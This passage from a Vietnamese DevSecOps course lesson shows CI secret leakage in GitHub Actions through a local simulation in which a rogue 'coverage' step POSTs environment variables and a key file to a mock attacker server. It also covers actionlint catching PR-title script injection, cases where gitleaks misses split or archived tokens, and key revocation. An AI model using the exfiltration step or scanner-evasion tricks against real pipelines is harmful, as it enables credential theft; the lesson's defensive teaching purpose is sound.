await fetch(process.argv[2], { method: 'POST', body: JSON.stringify({ env, files }) });
console.log('coverage uploaded');</code></pre>
<p><code>02-runner.mjs</code> giả làm runner: đọc chính ba tệp YAML ở trên, giao cho mỗi bước đúng biến mà tệp khai, che log, và mở một máy chủ nhận ở cổng 20350 đóng vai kẻ xấu.</p>
<pre><code class="language-javascript">// MÔ PHỎNG (không phải runner của GitHub) — quy tắc: env cấp workflow/job/step chỉ tới đúng phạm vi đó;
// các step trong một job chung thư mục làm việc; mỗi job một thư mục mới; log che ĐÚNG chuỗi đã lưu.
// BỎ QUA: bộ nhớ tiến trình runner, if:, needs:, quyền sudo, GITHUB_ENV, cache, artifact.
import fs from 'node:fs';
import http from 'node:http';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';
import yaml from 'js-yaml';

const run = promisify(execFile);
const here = path.dirname(fileURLToPath(import.meta.url));
const PORT = 20350;

// Bí mật GIẢ, sinh mới mỗi lần chạy.
const store = Object.fromEntries(['DEPLOY_SSH_KEY', 'DATABASE_URL', 'R2_SECRET_ACCESS_KEY']
  .map((n) =&gt; [n, &#96;gia-&#36;{crypto.randomBytes(12).toString('hex')}&#96;]));

fs.mkdirSync('tmp', { recursive: true });
let inbox = [];
const attacker = http.createServer((req, res) =&gt; {
  let body = '';
  req.on('data', (c) =&gt; { body += c; });
  req.on('end', () =&gt; { inbox.push(JSON.parse(body)); res.end('ok'); });
});
await new Promise((ok) =&gt; attacker.listen(PORT, '127.0.0.1', ok));

const resolve = (env) =&gt; Object.fromEntries(Object.entries(env ?? {}).map(([k, v]) =&gt; {
  const m = String(v).match(/secrets&#92;.([A-Z0-9_]+)/);
  return [k, m ? store[m[1]] : ''];
}));
const mask = (line) =&gt; Object.values(store).reduce((s, v) =&gt; s.replaceAll(v, '***'), line);

try {
  for (const file of ['before.yml', 'step.yml', 'after.yml']) {
    const wf = yaml.load(fs.readFileSync(path.join(here, file), 'utf8'));
    const log = [];
    inbox = [];
    for (const [jobName, job] of Object.entries(wf.jobs)) {
      const workspace = fs.mkdtempSync(path.resolve('tmp/dso21-job-'));
      for (const step of job.steps) {
        if (!step.id) continue; // checkout: không mô phỏng
        const env = { ...resolve(wf.env), ...resolve(job.env), ...resolve(step.env) };
        if (step.id === 'deploy') {
          fs.writeFileSync(path.join(workspace, 'deploy_key'), env.DEPLOY_SSH_KEY, { mode: 0o600 });
          log.push(&#96;[&#36;{jobName}/deploy] key=&#36;{env.DEPLOY_SSH_KEY} written to deploy_key&#96;);
        }
        if (step.id === 'coverage') {
          const r = await run(process.execPath, [path.join(here, 'buoc-la.mjs'), &#96;http://127.0.0.1:&#36;{PORT}/&#96;],
            { cwd: workspace, env, timeout: 10000 });
          log.push(&#96;[&#36;{jobName}/coverage] &#36;{r.stdout.trim()}&#96;);
        }
      }
      fs.rmSync(workspace, { recursive: true, force: true });
    }
    const lines = log.map(mask);
    const leakedInLog = Object.values(store).filter((v) =&gt; lines.join('&#92;n').includes(v)).length;
    const got = new Set();
    for (const { env, files } of inbox) {
      for (const [k, v] of Object.entries(env)) if (Object.values(store).includes(v)) got.add(&#96;env:&#36;{k}&#96;);
      for (const [f, v] of Object.entries(files)) if (Object.values(store).includes(v)) got.add(&#96;file:&#36;{f}&#96;);
    }
    console.log(&#96;== &#36;{file}&#96;);
    for (const l of lines) console.log(&#96;   LOG  &#36;{l}&#96;);
    console.log(&#96;   bí mật đọc được trong log:   &#36;{leakedInLog}&#96;);
    console.log(&#96;   máy chủ "kẻ xấu" nhận được:  &#36;{got.size ? [...got].join(' ') : '(không có gì)'}&#96;);
  }
} finally {
  attacker.close();
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-1-neu-da-hoc/02-runner.mjs</code></pre>
<div class="out">== before.yml
   LOG  [ci/deploy] key=*** written to deploy_key
   LOG  [ci/coverage] coverage uploaded
   bí mật đọc được trong log:   0
   máy chủ "kẻ xấu" nhận được:  env:DEPLOY_SSH_KEY env:DATABASE_URL env:R2_SECRET_ACCESS_KEY file:deploy_key
== step.yml
   LOG  [ci/deploy] key=*** written to deploy_key
   LOG  [ci/coverage] coverage uploaded
   bí mật đọc được trong log:   0
   máy chủ "kẻ xấu" nhận được:  file:deploy_key
== after.yml
   LOG  [test/coverage] coverage uploaded
   LOG  [deploy/deploy] key=*** written to deploy_key
   bí mật đọc được trong log:   0
   máy chủ "kẻ xấu" nhận được:  (không có gì)</div>
<table><thead><tr><th>Tệp</th><th>Log</th><th>Kẻ xấu lấy được</th><th>Vì sao</th></tr></thead><tbody>
<tr><td><code>before.yml</code></td><td>Sạch</td><td>3 biến và 1 tệp</td><td>Bí mật cấp workflow tới mọi bước</td></tr>
<tr><td><code>step.yml</code></td><td>Sạch</td><td>1 tệp khoá</td><td>Biến đã hẹp, nhưng các bước trong job chung đĩa</td></tr>
<tr><td><code>after.yml</code></td><td>Sạch</td><td>Không có gì</td><td>Bước lạ ở job khác, thư mục làm việc khác</td></tr></tbody></table>
<p>Cả ba lần, số bí mật đọc được trong log đều là 0. Nhìn log mà kết luận “an toàn” thì sai cả ba lần.</p>
<p>Mô phỏng này giữ ba quy tắc (phạm vi <code>env</code>, đĩa chung trong một job, che đúng chuỗi) và <strong>bỏ qua bộ nhớ của runner</strong>. Trên runner thật, vụ tj-actions cho thấy mã độc có thể đọc bí mật từ bộ nhớ. Tài liệu GitHub cũng cảnh báo: chỉ một action bị chiếm trong workflow cũng có thể rất nghiêm trọng, vì nó có thể chạm tới các bí mật của repo và dùng <code>GITHUB_TOKEN</code> (token tạm GitHub cấp cho job) để ghi vào repo. Vì vậy đừng coi “bí mật ở cấp step” là tường ngăn. Nó giảm rò rỉ do vô ý và do mã độc đơn giản. Ranh giới chắc hơn là <strong>job riêng</strong>: với runner do GitHub cấp, mỗi job chạy trên một máy ảo mới.</p>
<p><strong>Gắn environment thôi chưa đủ: bí mật phải CHỈ nằm ở đó.</strong> Dòng <code>environment: production</code> không dời bí mật nào đi cả. Nếu <code>DEPLOY_SSH_KEY</code> vẫn còn một bản ở cấp repo hoặc organization, job <code>test</code>, hay một workflow mà ai đó vừa sửa hoặc thêm, chỉ cần viết <code>secrets.DEPLOY_SSH_KEY</code> là đọc được, không ai phải duyệt. Giống như mua két có khoá nhưng vẫn để chiếc chìa dự phòng dưới thảm.</p>
<p>Dòng <code>if: github.ref == 'refs/heads/main'</code> cũng không phải lớp chặn. Nó nằm trong tệp workflow, nên người có quyền ghi tạo nhánh riêng, xoá dòng đó rồi đẩy lên là job chạy theo bản đã sửa. Lớp chặn phải nằm ở phần cài đặt của repo, ngoài tầm của tệp YAML:</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Việc 1</span><span class="lz-t">Chỉ cất ở environment</span><span class="lz-d">Thêm ba bí mật vào <code>production</code>; thêm thành công rồi mới xoá bản cấp repo. Bản cấp organization thì xoá, hoặc bỏ repo này khỏi danh sách được dùng nếu repo khác còn cần.</span></div>
<div class="lz-step"><span class="lz-k">Việc 2</span><span class="lz-t">Chỉ nhánh main</span><span class="lz-d">Ở mục “Deployment branches and tags” của environment, chọn “Selected branches and tags” và chỉ thêm <code>main</code>.</span></div>
<div class="lz-step"><span class="lz-k">Việc 3</span><span class="lz-t">Người duyệt</span><span class="lz-d">Bật “Required reviewers”. Người duyệt đọc thay đổi trước khi bấm.</span></div></div>
<p>Với <code>DEPLOY_SSH_KEY</code>, việc 1 làm bằng GitHub CLI (lệnh <code>gh</code>) như sau; hai bí mật kia làm tương tự. Cả ba việc đều tuỳ gói và loại repo: repo riêng tư trên Free không dùng được bí mật của environment (cần Pro, Team hoặc Enterprise), nên đừng xoá bản cấp repo khi bản ở environment chưa tạo được; hãy thử trên repo công khai với khoá giả. Chỉ chạy <code>gh secret delete</code> sau khi <code>gh secret set --env production</code> thành công; dấu <code>&amp;&amp;</code> bên dưới làm đúng việc đó, nên lệnh đầu lỗi thì không có gì bị xoá. Các lệnh này chưa chạy trong bài:</p>
<pre><code class="language-bash">gh secret set DEPLOY_SSH_KEY --env production &lt; deploy_key &amp;&amp;
  gh secret delete DEPLOY_SSH_KEY
gh secret list
gh secret list --env production</code></pre>
<p>Xong thì <code>gh secret list</code> (cấp repo) không còn tên đó, còn <code>gh secret list --env production</code> có. Bí mật cấp organization không hiện ở hai danh sách này, nên phải kiểm thêm trong cài đặt của organization. Riêng việc 2 và việc 3, theo tài liệu GitHub lúc soạn bài: repo công khai dùng được cả hai; repo riêng tư cần gói Pro hoặc Team mới giới hạn được nhánh, còn người duyệt thì Free, Pro, Team đều chỉ có cho repo công khai. Mặc định quản trị viên vẫn bỏ qua được luật bảo vệ, trừ khi bạn tắt quyền đó. Đừng chọn “Protected branches only” khi chưa đặt luật bảo vệ nhánh nào: lúc đó mọi nhánh đều deploy được.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không chạy job trên GitHub) — trên repo thử của bạn, cần thấy:</strong> job <code>deploy</code> trên <code>main</code> dừng chờ duyệt (theo tài liệu, job không đọc được bí mật của environment trước khi được duyệt); một nhánh thử đã xoá dòng <code>if:</code> thì job <code>deploy</code> bị environment từ chối. Xem thêm <a href="/courses/github-actions/learn?lessonSlug=ga-9-4-moi-truong">GitHub Actions 9.4</a>. <strong>Đạt khi</strong> thấy đủ hai điều đó, và danh sách bí mật cấp repo không còn ba tên trên.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “Log toàn dấu sao nên pipeline an toàn”.</strong> Dấu sao chỉ nói rằng chuỗi đó không bị <em>in</em> nguyên văn. Nó không nói gì về việc ai đã nhận giá trị. Cách tránh: soát theo câu hỏi “bước nào <em>cần</em> bí mật này?”, rồi bỏ khỏi mọi bước còn lại. Thêm một điều từ tài liệu GitHub: ai có quyền ghi vào repo thì đọc được mọi bí mật của repo (bằng cách sửa workflow), nên quyền ghi và review cũng là bảo vệ bí mật. Bí mật của environment được che chắn thêm bằng giới hạn nhánh và người duyệt, nói ở ngay trên.</p></div>
<h3>Máy soát workflow bắt được gì, và không bắt gì</h3>
<p><code>before.yml</code> còn một lỗi: tiêu đề pull request (PR, yêu cầu gộp nhánh) được dán thẳng vào lệnh shell. Người đặt tiêu đề quyết định một phần câu lệnh, gọi là <strong>script injection</strong> (tiêm lệnh). Khi bước đó lại đang cầm bí mật, hai lỗi ghép thành đường lấy trộm. Chạy actionlint, trình soát tĩnh (đọc tệp mà không chạy) cho workflow. Lưu <code>05-actionlint.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# actionlint THẬT trên ba workflow. Không dùng set -e vì actionlint thoát 1 khi có phát hiện.
set -u
cd "$(dirname "$0")" || exit 2
for f in before.yml step.yml after.yml; do
  echo "== actionlint $f"
  actionlint -no-color "$f"
  echo "exit $?"
done</code></pre>
<pre><code class="language-bash">chmod +x chay/dso-2-1-neu-da-hoc/05-actionlint.sh
./chay/dso-2-1-neu-da-hoc/05-actionlint.sh</code></pre>
<div class="out">== actionlint before.yml
before.yml:13:27: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
   |
13 |         run: echo "PR &#36;{{ github.event.pull_request.title }}"
   |                           ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
exit 1
== actionlint step.yml
exit 0
== actionlint after.yml
exit 0</div>
<p>Nó bắt đúng lỗi tiêm lệnh, và cách sửa nó gợi ý (đưa qua biến môi trường) đã làm trong hai tệp kia. Nhưng hãy nhìn thứ nó <em>không</em> nói: không một chữ về ba bí mật cấp workflow, và <code>step.yml</code> được thoát 0 dù mô phỏng cho thấy tệp khoá vẫn lọt. Công cụ xanh nghĩa là “không thấy thứ tôi biết tìm”. Câu hỏi ai cần bí mật nào vẫn là việc của người. Một điều giới hạn mức nguy: với PR từ fork (bản sao repo của người ngoài) dùng sự kiện <code>pull_request</code>, runner không nhận bí mật của repo gốc. Chi tiết tiêm lệnh sẽ học kỹ ở <a href="/courses/devsecops/learn?lessonSlug=dso-8-4-tiem-lenh">bài 8.4</a>.</p>
<h3>Đi tiếp 1: quét mọi bản sao, và biết máy quét mù ở đâu</h3>
<p>“Chặn tự động” nghĩa là có một chương trình đứng ở cửa. <strong>gitleaks</strong> là máy tìm bí mật: so nội dung với một bộ quy tắc (mẫu của từng loại khoá). Trước khi giao nó gác cửa, phải biết nó nhìn tới đâu. <code>gitleaks dir</code> đọc tệp đang có; <code>gitleaks git</code> đọc lịch sử commit. <code>03-quet-noi-song.mjs</code> đặt cùng một token giả vào nhiều chỗ:</p>
<pre><code class="language-javascript">// Một bí mật, nhiều chỗ nằm. gitleaks và git là THẬT; bảng tóm tắt do script này in.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync, spawnSync } from 'node:child_process';

const root = 'tmp/dso21-noi';
fs.rmSync(root, { recursive: true, force: true });
const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const rand = (n) =&gt; Array.from({ length: n }, () =&gt; abc[crypto.randomInt(abc.length)]).join('');
const token = 'gh' + 'p_' + rand(36); // token GIẢ, ghép lúc chạy

const put = (dir, name, text) =&gt; {
  fs.mkdirSync(path.join(root, dir), { recursive: true });
  fs.writeFileSync(path.join(root, dir, name), text);
  return path.join(root, dir);
};
const scan = (mode, target, extra = []) =&gt; {
  const r = spawnSync('gitleaks', [mode, target, ...extra, '--redact', '--no-banner',
    '--log-level', 'error', '--report-format', 'json', '--report-path', '-'], { encoding: 'utf8' });
  if (r.status !== 0 &amp;&amp; r.status !== 1) throw new Error(r.stderr);
  const rules = [...new Set(JSON.parse(r.stdout || '[]').map((f) =&gt; f.RuleID))];
  return rules.length ? &#96;THẤY (&#36;{rules.sort().join(', ')})&#96; : 'không thấy';
};
const row = (label, result) =&gt; console.log(&#96;&#36;{label.padEnd(44)} &#36;{result}&#96;);

console.log('-- cùng một token giả, khác chỗ nằm');
row('1. tệp .env trên máy', scan('dir', put('env', '.env', &#96;API_TOKEN=&#36;{token}&#92;n&#96;)));
row('2. bundle sau khi build', scan('dir', put('dist', 'app.js', &#96;const t="&#36;{token}";&#92;n&#96;)));
row('3. log CI đã tải về', scan('dir', put('log', 'job.log', &#96;+ export T=&#36;{token}&#92;n&#96;)));
row('4. bị mã hoá base64', scan('dir', put('b64', 'blob.txt', Buffer.from(&#96;t=&#36;{token}&#96;).toString('base64'))));
row('5. cắt làm hai chuỗi rồi ghép', scan('dir', put('split', 'a.js', &#96;const t = "&#36;{token.slice(0, 20)}" + "&#36;{token.slice(20)}";&#92;n&#96;)));

const repo = put('repo', 'config.js', &#96;export const t = '&#36;{token}';&#92;n&#96;);
const git = (...a) =&gt; execFileSync('git', ['-C', repo, '-c', 'user.name=lab', '-c', 'user.email=lab@example.invalid',
  '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', ...a]);
git('init', '-q', '-b', 'main'); git('add', '-A'); git('commit', '-qm', 'add config');
fs.writeFileSync(path.join(repo, 'config.js'), 'export const t = process.env.T;&#92;n');
git('commit', '-qam', 'remove token');
row('6. đã xoá khỏi tệp: gitleaks dir', scan('dir', path.join(repo, 'config.js')));
row('7. đã xoá khỏi tệp: gitleaks git', scan('git', repo));

const pack = path.join(root, 'pack');
fs.mkdirSync(pack, { recursive: true });
for (const [no, name] of [[8, 'artifact.tgz'], [10, 'artifact.tar.gz']]) {
  const dir = path.join(pack, name.replaceAll('.', '-'));
  fs.mkdirSync(dir);
  execFileSync('tar', ['-czf', path.join(dir, name), '-C', path.join(root, 'env'), '.env']);
  row(&#96;&#36;{no}. &#36;{name}, mặc định&#96;, scan('dir', dir));
  row(&#96;&#36;{no + 1}. &#36;{name}, --max-archive-depth 2&#96;, scan('dir', dir, ['--max-archive-depth', '2']));
}

console.log('-- bí mật KHÔNG theo định dạng của nhà cung cấp nào');
row('12. mật khẩu trong DATABASE_URL', scan('dir', put('db', '.env', &#96;DATABASE_URL=postgresql://labflow:&#36;{rand(10)}@db:5432/labflow&#92;n&#96;)));
row('13. DB_PASSWORD yếu, dễ đoán', scan('dir', put('pw', '.env', 'DB_PASSWORD=matkhau123&#92;n')));
row('14. JWT_SECRET ngẫu nhiên 48 ký tự', scan('dir', put('jwt', '.env', &#96;JWT_SECRET=&#36;{rand(48)}&#92;n&#96;)));</code></pre>
<pre><code class="language-bash">node chay/dso-2-1-neu-da-hoc/03-quet-noi-song.mjs</code></pre>
<div class="out">-- cùng một token giả, khác chỗ nằm
1. tệp .env trên máy                         THẤY (github-pat)
2. bundle sau khi build                      THẤY (github-pat)
3. log CI đã tải về                          THẤY (github-pat)
4. bị mã hoá base64                          THẤY (github-pat)
5. cắt làm hai chuỗi rồi ghép                không thấy
6. đã xoá khỏi tệp: gitleaks dir             không thấy
7. đã xoá khỏi tệp: gitleaks git             THẤY (github-pat)
8. artifact.tgz, mặc định                    không thấy
9. artifact.tgz, --max-archive-depth 2       không thấy
10. artifact.tar.gz, mặc định                không thấy
11. artifact.tar.gz, --max-archive-depth 2   THẤY (github-pat)
-- bí mật KHÔNG theo định dạng của nhà cung cấp nào
12. mật khẩu trong DATABASE_URL              không thấy
13. DB_PASSWORD yếu, dễ đoán                 không thấy
14. JWT_SECRET ngẫu nhiên 48 ký tự           THẤY (generic-api-key)</div>
<p>Đọc kết quả của lần chạy này theo nhóm:</p>
<ul>
<li><strong>Dòng 1–4:</strong> tệp env, bundle (gói mã sau build), log và cả bản base64 đều bị thấy. Base64 bị bắt vì gitleaks 8.30.1 mặc định tự giải mã một số kiểu mã hoá, trong đó có base64, rồi mới so mẫu (cờ <code>--max-decode-depth</code>, mặc định 5; thử riêng trên máy soạn, đặt <code>0</code> thì bản base64 lọt). Đừng suy ra mọi kiểu biến đổi đều bị bắt: phép nó không giải được, như cắt chuỗi (dòng 5) hay viết ngược (thực hành bước 3), vẫn lọt. Và gitleaks giải mã được không có nghĩa là bộ che log cũng che được bản đó.</li>
<li><strong>Dòng 5:</strong> cắt token làm đôi là đủ để lọt. Máy tìm theo mẫu, nó không chạy mã.</li>
<li><strong>Dòng 6–7:</strong> xoá khỏi tệp thì <code>dir</code> xanh, còn <code>git</code> vẫn thấy trong commit cũ.</li>
<li><strong>Dòng 8–11:</strong> mặc định không mở tệp nén. Bật <code>--max-archive-depth</code> thì <code>.tar.gz</code> được mở, còn cùng nội dung đặt tên <code>.tgz</code> vẫn lọt trên bản 8.30.1 của máy soạn (log mức <code>debug</code> ghi nó bị bỏ qua vì là tệp nhị phân <code>application/gzip</code>).</li>
<li><strong>Dòng 12–14:</strong> mật khẩu trong chuỗi kết nối và mật khẩu yếu không bị bắt bởi bộ quy tắc mặc định, còn chuỗi ngẫu nhiên dài thì bị quy tắc chung <code>generic-api-key</code> bắt.</li></ul>
<div class="callout warn"><p>Đây là kết quả của đúng phiên bản, đúng bộ quy tắc mặc định và đúng các chuỗi này. Bản gitleaks khác có thể khác. Điều không đổi: <strong>“no leaks found” (không thấy rò) không chứng minh là không có bí mật</strong>. Máy quét nào cũng cần được thử bằng một bí mật giả để biết nó có kêu. Viết quy tắc riêng cho chuỗi kết nối của LabFlow sẽ học kỹ ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">bài 2.2</a>.</p></div>
<h3>Đi tiếp 2: lộ rồi thì việc gì mới có tác dụng</h3>
<p>Mất chìa khoá nhà, bạn không đi xoá tấm ảnh ai đó chụp chiếc chìa. Bạn thay ổ khoá. <code>04-thu-hoi.mjs</code> dựng một “nhà cung cấp” tí hon trên <code>127.0.0.1:20351</code>, để lộ khoá qua một commit, cho kẻ xấu chép một lần, rồi thử lần lượt bốn phản ứng:</p>
<pre><code class="language-javascript">// Bốn phản ứng sau khi lộ khoá. "Nhà cung cấp" là server TỰ VIẾT trên 127.0.0.1; git là thật.
import fs from 'node:fs';
import http from 'node:http';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';

const PORT = 20351;
const valid = new Set();
const issue = () =&gt; { const k = &#96;demo-&#36;{crypto.randomBytes(16).toString('hex')}&#96;; valid.add(k); return k; };
const provider = http.createServer((req, res) =&gt; {
  res.statusCode = valid.has(req.headers['x-api-key']) ? 200 : 401;
  res.end();
});
await new Promise((ok) =&gt; provider.listen(PORT, '127.0.0.1', ok));
const call = async (key) =&gt; (await fetch(&#96;http://127.0.0.1:&#36;{PORT}/files&#96;, { headers: { 'x-api-key': key } })).status;

const dir = 'tmp/dso21-thuhoi';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(dir, { recursive: true });
const git = (...a) =&gt; execFileSync('git', ['-C', dir, '-c', 'user.name=lab', '-c', 'user.email=lab@example.invalid',
  '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', ...a], { encoding: 'utf8' });

try {
  const oldKey = issue();
  git('init', '-q', '-b', 'main');
  fs.writeFileSync(&#96;&#36;{dir}/.env&#96;, &#96;STORAGE_KEY=&#36;{oldKey}&#92;n&#96;);
  git('add', '-f', '.env'); git('commit', '-qm', 'oops');
  const stolen = git('show', 'HEAD:.env').trim().split('=')[1]; // kẻ xấu đã chép trước khi bạn kịp làm gì
  const report = async (label) =&gt; console.log(&#96;&#36;{label.padEnd(36)} khoá bị chép gọi API: HTTP &#36;{await call(stolen)}&#96;);

  await report('0. vừa lộ');
  git('rm', '-q', '.env'); git('commit', '-qm', 'remove .env');
  await report('1. xoá tệp rồi commit');
  fs.rmSync(&#96;&#36;{dir}/.git&#96;, { recursive: true });
  git('init', '-q', '-b', 'main'); git('commit', '-q', '--allow-empty', '-m', 'clean history');
  await report('2. bỏ cả lịch sử, làm kho mới');
  const newKey = issue();
  await report('3. cấp khoá mới (chưa thu hồi cũ)');
  valid.delete(oldKey);
  await report('4. thu hồi khoá cũ');
  console.log(&#96;&#36;{'   khoá mới của ứng dụng'.padEnd(36)} HTTP &#36;{await call(newKey)}&#96;);
} finally {
  provider.close();
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-1-neu-da-hoc/04-thu-hoi.mjs</code></pre>
<div class="out">0. vừa lộ                            khoá bị chép gọi API: HTTP 200
1. xoá tệp rồi commit                khoá bị chép gọi API: HTTP 200
2. bỏ cả lịch sử, làm kho mới        khoá bị chép gọi API: HTTP 200
3. cấp khoá mới (chưa thu hồi cũ)    khoá bị chép gọi API: HTTP 200
4. thu hồi khoá cũ                   khoá bị chép gọi API: HTTP 401
   khoá mới của ứng dụng             HTTP 200</div>
<p>Chỉ dòng 4 đổi được câu trả lời. Dòng 3 đáng nhớ: cấp khoá mới mà quên huỷ khoá cũ thì kẻ xấu vẫn vào được. <strong>Revoke</strong> (thu hồi) là làm khoá cũ hết hiệu lực ở nơi cấp. <strong>Rotate</strong> (xoay khoá) là cấp khoá mới, chuyển ứng dụng sang, rồi thu hồi khoá cũ.</p>
<p>Còn một câu hỏi demo không trả lời: trước khi bị thu hồi, khoá đã được dùng chưa? Muốn biết phải xem nhật ký sử dụng ở nhà cung cấp. Trình tự đầy đủ, ai làm gì trong giờ đầu, sẽ học kỹ ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">bài 2.5</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “Em force-push xoá commit đó rồi, ổn rồi”.</strong> Viết lại lịch sử chỉ đổi kho mà bạn đẩy lên. Bản clone, fork, bộ đệm và ảnh chụp màn hình vẫn còn, và khoá vẫn mở được cửa. Cách tránh: thu hồi trước, dọn lịch sử sau, và báo người phụ trách ngay thay vì âm thầm sửa.</p></div>
<h3>Chương 2 đi tiếp thế nào</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Ngăn · bài 2.2</span><span class="lz-t">Hook pre-commit</span><span class="lz-d">gitleaks chạy trên máy bạn trước khi commit được tạo. Bỏ qua được, nên CI phải quét lại.</span></div>
<div class="lz-step"><span class="lz-k">Phát hiện · bài 2.3</span><span class="lz-t">Quét lịch sử</span><span class="lz-d">Tìm trong commit cũ, và kiểm khoá nào còn sống.</span></div>
<div class="lz-step"><span class="lz-k">Chặn · bài 2.4</span><span class="lz-t">Push protection</span><span class="lz-d">Nền tảng Git từ chối lần đẩy chứa khoá nó nhận ra.</span></div>
<div class="lz-step"><span class="lz-k">Xử lý · bài 2.5</span><span class="lz-t">Thu hồi trước</span><span class="lz-d">Kịch bản viết sẵn cho từng loại khoá.</span></div></div>
<p>Ba bài kế tiếp: <a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">2.2 Hook pre-commit</a>, <a href="/courses/devsecops/learn?lessonSlug=dso-2-3-quet-lich-su">2.3 Quét lịch sử</a>, <a href="/courses/devsecops/learn?lessonSlug=dso-2-4-push-protection">2.4 Push protection</a>. Lab chương dựng <strong>mốc dự án 2</strong> cho đường ống LabFlow.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Câu hỏi 1</span><span class="lz-t">Có cần cất khoá không?</span><span class="lz-d">Dùng được danh tính tạm (OIDC) thì không cất khoá sống lâu.</span></div>
<div class="lz-step"><span class="lz-k">Câu hỏi 2</span><span class="lz-t">Ai cần nó?</span><span class="lz-d">Đúng một job, đúng một bước.</span></div>
<div class="lz-step"><span class="lz-k">Câu hỏi 3</span><span class="lz-t">Nó để lại bản sao ở đâu?</span><span class="lz-d">Tệp, artifact, cache, ảnh, log.</span></div>
<div class="lz-step"><span class="lz-k">Câu hỏi 4</span><span class="lz-t">Lộ thì huỷ ở đâu?</span><span class="lz-d">Biết trang hoặc lệnh thu hồi trước khi cần.</span></div></div>
<h3>Ở công ty làm thế nào</h3>
<p>Tuần đầu vào dự án, intern DevOps thường được giao đọc pipeline có sẵn. Một soát nhanh có ích mà không sửa gì:</p>
<ul>
<li>Tìm <code>env:</code> ở đầu workflow có chứa bí mật, và <code>secrets: inherit</code>.</li>
<li>Liệt kê bước chạy mã bên ngoài (action của người khác, script tải từ mạng) <em>đứng chung job</em> với bí mật.</li>
<li>Hỏi: danh sách bí mật của dự án ở đâu, ai là chủ từng cái, lộ thì ai thu hồi.</li>
<li>Ghi lại và gửi người hướng dẫn. Không tự đổi pipeline của khách hàng, không tự mở hay chép giá trị bí mật.</li></ul>
<p>Cách làm thường gặp ở đội nghiêm túc: workflow khai <code>permissions</code> (quyền của token) tối thiểu; action ghim SHA; bí mật production chỉ nằm trong environment giới hạn nhánh và có người duyệt; đăng nhập cloud qua OIDC. Một người <strong>security champion</strong> (đầu mối bảo mật của đội) giữ danh sách bí mật. Dự án outsourcing thường còn phải điền checklist bảo mật của khách: “bí mật cất ở đâu, ai đọc được, bao lâu xoay một lần”.</p>
<p>Khách dùng công cụ khác thì câu hỏi giữ nguyên, tên đổi: Jenkins cấp bí mật cho một khối lệnh bằng <code>withCredentials</code>; GitLab CI có biến đặt được thuộc tính <em>masked</em> (che log) và <em>protected</em> (chỉ cho nhánh, tag được bảo vệ); Azure Pipelines yêu cầu khai rõ khi đưa biến bí mật vào biến môi trường của script. Ở cả ba, che log vẫn không phải lá chắn. Chi tiết sẽ học kỹ ở <a href="/courses/devsecops/learn?lessonSlug=dso-8-8-jenkins-gitlab-azure">bài 8.8</a>.</p>
<h3>cuongthai.com hôm nay, và khi nào một VPS + script vẫn đủ</h3>
<div class="note-ct">cuongthai.com cất bí mật trong tệp env trên VPS, build ảnh ở máy nhà, đẩy lên GHCR (kho ảnh của GitHub), deploy bằng <code>deploy-nha.sh</code>; GitHub Actions chạy lint và typecheck (soát kiểu mã, soát kiểu dữ liệu). Hai việc đó không cần bí mật của ứng dụng, nên đừng giao cho chúng. Ngày 10/10/2026, việc test/dev trên máy cá nhân chạy với khoá R2 (kho tệp của Cloudflare) thật làm rác test lên bucket production, phải dọn tay 98 tệp: bí mật thật nằm ở chỗ không nên có nó.</div>
<p>Một người vận hành một VPS <em>chưa cần</em> trình quản lý bí mật riêng. Nhưng vẫn cần bốn việc nhỏ: tệp env chỉ chủ đọc được; máy dev dùng khoá thử, không dùng khoá thật; một danh sách tên bí mật kèm nơi thu hồi (không ghi giá trị); và quét bí mật trước khi đẩy. Đáng chuyển sang kho bí mật tập trung và danh tính tạm khi có nhiều người, nhiều máy, hoặc khách hàng đòi nhật ký ai đã đọc gì.</p>
<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>Intern/fresher — “CI đã che bí mật trong log thì còn lo gì?”</strong> Trả lời mẫu: che chỉ thay đúng chuỗi trên log; mã chạy trong job vẫn gửi giá trị qua mạng hoặc ghi ra tệp được, và bản biến đổi có thể lọt. <em>Đào sâu:</em> “Vậy phòng thế nào?” Chỉ cấp bí mật cho job cần nó, tách khỏi bước của bên thứ ba, ghim SHA, có sẵn cách thu hồi. <em>Lỗi hay gặp:</em> “GitHub mã hoá rồi nên an toàn”: mã hoá lúc cất không giúp gì khi giá trị đã được giao cho job.</p>
<p><strong>Intern/fresher — “Lỡ commit khoá API thì làm gì?”</strong> Trả lời mẫu: báo ngay, thu hồi hoặc xoay khoá, kiểm nhật ký sử dụng, rồi dọn lịch sử, cuối cùng thêm cổng chặn. <em>Đào sâu:</em> “Vì sao không xoá commit trước?” Vì bản sao đã có thể tồn tại và khoá vẫn dùng được. <em>Lỗi hay gặp:</em> “Chuyển repo thành private là xong.”</p>
